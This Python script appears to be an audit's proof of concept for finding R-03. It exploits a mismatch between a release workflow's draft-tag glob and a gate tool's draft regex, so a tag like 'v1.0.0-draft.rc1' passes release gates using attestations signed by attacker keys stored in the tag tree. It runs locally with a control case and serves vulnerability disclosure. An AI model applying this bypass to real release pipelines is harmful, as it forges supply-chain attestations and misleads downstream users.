#!/usr/bin/env python3
"""PoC R-03: the workflows classify "draft" with the bash glob `*-draft.*` (release.yml:95, deploy-site.yml:145).
The gate's --skip-if-draft uses ^v[0-9]+\\.[0-9]+\\.[0-9]+-draft\\.[0-9]+$ (verify_rc1_gate.py:47).
Tags such as v1.0.0-draft.rc1 pass the workflow tag regex (release.yml:29). They take the "draft" branch, which does NOT stage
origin/main:conformance/implementer-signers and omits --implementer-signers. The tool then treats them as NON-draft
and runs the full gate against the TAG TREE's conformance/implementer-signers, so a release signer can self-attest.

The PoC runs the verbatim `run:` blocks (release.yml:29-74 + :95-111, deploy-site.yml stage/resolve/:144-161) against a
local bare origin. origin/main's implementer-signers lists the honest go/rust keys. The tag tree carries its own
implementer-signers with the attacker's keys, plus a manifest signed by those keys.
Control: identical content under tag v1.0.0-rc9 (non-draft branch) must fail.
Optional --with-speclint: also runs the REAL tools/speclint.py (release.yml:86-89 verbatim, LIVE, ~2-5 min) on the tag.
"""
from __future__ import annotations

import json
import re
import shutil
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import rc1lib as L  # noqa: E402


def main() -> int:
    with_speclint = "--with-speclint" in sys.argv
    work = L.DEFAULT_WORK / "poc" / "draftglob"
    if work.exists():
        shutil.rmtree(work)
    clone = L.ensure_clone(work)
    G = L.load_gate(clone / "tools" / "verify_rc1_gate.py")
    K = work / "keys"
    L.gen_keys(K, ["go", "rust", "release", "att_go", "att_rust"])
    canon = L.canonical_ndjson(work)
    shim = L.make_python_shim(work / "shim")
    ry = (clone / ".github/workflows/release.yml").read_text().split("\n")
    rx, glob = re.search(r"=~ (\^v\S+\$) \]\]", ry[28]).group(1), re.search(r"!= (\S+) \]\]", ry[94]).group(1)
    print(f"release.yml:29 regex {rx}   release.yml:95 glob {glob}   tool DRAFT_TAG_RE {G.DRAFT_TAG_RE.pattern}")
    mism = []
    for t in ("v1.0.0-draft.22", "v1.0.0-draft.22.1", "v1.0.0-draft.rc1", "v1.0.0-draft.final", "v1.0.0-draft.", "v1.0.0-rc1", "v1.0.0"):
        v, g = L.run(["bash", "-c", f'TAG={t!r}; [[ "$TAG" =~ {rx} ]] && echo -n "valid " || echo -n "invalid "; '
                                    f'[[ "$TAG" != {glob} ]] && echo nondraft || echo draft']).stdout.decode().split()
        td = bool(G.DRAFT_TAG_RE.fullmatch(t))
        print(f"  {t:20s} workflow:{v:7s} branch={g:8s} tool={'draft' if td else 'non-draft'}{'   <-- MISMATCH' if (g == 'draft') != td and v == 'valid' else ''}")
        if (g == "draft") != td and v == "valid":
            mism.append(t)
    att = "\n".join([L.signer_line(L.IMPL["go"]["principal"], K, "att_go"), L.signer_line(L.IMPL["rust"]["principal"], K, "att_rust")]) + "\n"
    res = {}
    for tag in ("v1.0.0-draft.rc1", "v1.0.0-rc9"):
        wf = L.wf_origin(work, clone, tag, K, L.honest_signers(K))

        def mut(dev, tag=tag):
            L.relabel(dev, L.BASE_TAG, tag, L.corpus_rels(G, dev))
            (dev / "conformance" / "implementer-signers").write_text(att)
            dg = L.digests(G, dev, tag)
            man = L.build_manifest(K, tag, dg, L.CANON_SHA, L.CANON_ROWS, sign_keys={"go": "att_go", "rust": "att_rust"})
            (dev / "conformance" / "independent-verification.json").write_text(json.dumps(man, indent=2) + "\n")
        commit = L.wf_tag(wf, tag, mut)
        r = L.wf_runner(wf, tag, "r")
        rt = wf["base"] / "RUNNER_TEMP"
        rt.mkdir()
        env = {"TAG": tag, "RUNNER_TEMP": str(rt), "GITHUB_OUTPUT": str(rt / "gh_output")}
        yml = r / ".github/workflows/release.yml"
        s, a, b = L.extract_run_block(yml, L.RELEASE_STEPS["verify_tag"])
        rc_v, _ = L.run_step(s, r, env, shim, "verify_tag", wf["base"] / "logs")
        if with_speclint and tag == "v1.0.0-draft.rc1":
            s, a2, b2 = L.extract_run_block(yml, L.RELEASE_STEPS["speclint"])
            rc_s, o = L.run_step(s, r, env, shim, "speclint", wf["base"] / "logs")
            print(f"  {tag}: release.yml:{a2}-{b2} LIVE speclint exit={rc_s}")
            res["speclint_live"] = rc_s
        else:
            shutil.copyfile(canon, rt / "sl-rel-py.ndjson")
        s, a, b = L.extract_run_block(yml, L.RELEASE_STEPS["gate"])
        rc_g, o = L.run_step(s, r, env, shim, "gate", wf["base"] / "logs")
        rt2 = wf["base"] / "RUNNER_TEMP2"
        rt2.mkdir()
        env2 = {"RUNNER_TEMP": str(rt2), "GITHUB_OUTPUT": str(rt2 / "gh_output"), "INPUT_VERSION": tag, "INPUT_TAG_COMMIT": commit,
                "GITHUB_EVENT_NAME": "workflow_call", "GITHUB_REF": f"refs/tags/{tag}", "GITHUB_REF_NAME": tag, "TAG": tag}
        dy = r / ".github/workflows/deploy-site.yml"
        for k in ("stage", "resolve"):
            s2, _, _ = L.extract_run_block(dy, L.DEPLOY_STEPS[k])
            L.run_step(s2, r, env2, shim, "d-" + k, wf["base"] / "logs")
        (rt2 / "trusted/tools/speclint.py").write_text(f"import shutil,sys\nshutil.copyfile({str(canon)!r}, sys.argv[sys.argv.index('--emit-ndjson')+1])\n")
        s2, a3, b3 = L.extract_run_block(dy, L.DEPLOY_STEPS["gate"])
        rc_d, o2 = L.run_step(s2, r, env2, shim, "d-gate", wf["base"] / "logs")
        res[tag] = (rc_v, rc_g, rc_d)
        print(f"  {tag:18s} verify_tag(release.yml:29-74)={rc_v}  gate(release.yml:{a}-{b})={rc_g} :: {L.last_line(o)[:110]}")
        print(f"  {'':18s} deploy gate(deploy-site.yml:{a3}-{b3})={rc_d} :: {L.last_line(o2)[:110]}")
    ok = bool(mism) and res["v1.0.0-draft.rc1"] == (0, 0, 0) and res["v1.0.0-rc9"][0] == 0 and res["v1.0.0-rc9"][1] != 0 and res["v1.0.0-rc9"][2] != 0
    if with_speclint:
        ok = ok and res.get("speclint_live") == 0
    if ok:
        print(f"RESULT: CONFIRMED -- {len(mism)} valid tags ({', '.join(mism)}) take the workflow draft branch but are non-draft for the tool; "
              "v1.0.0-draft.rc1 passes both workflow gate steps with attestations signed by keys present only in the tag tree (v1.0.0-rc9 control fails)")
        return 0
    print(f"RESULT: NOT-CONFIRMED -- mism={mism} res={res}")
    return 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except Exception as exc:  # noqa: BLE001
        print(f"RESULT: NOT-CONFIRMED -- error: {exc}")
        sys.exit(2)
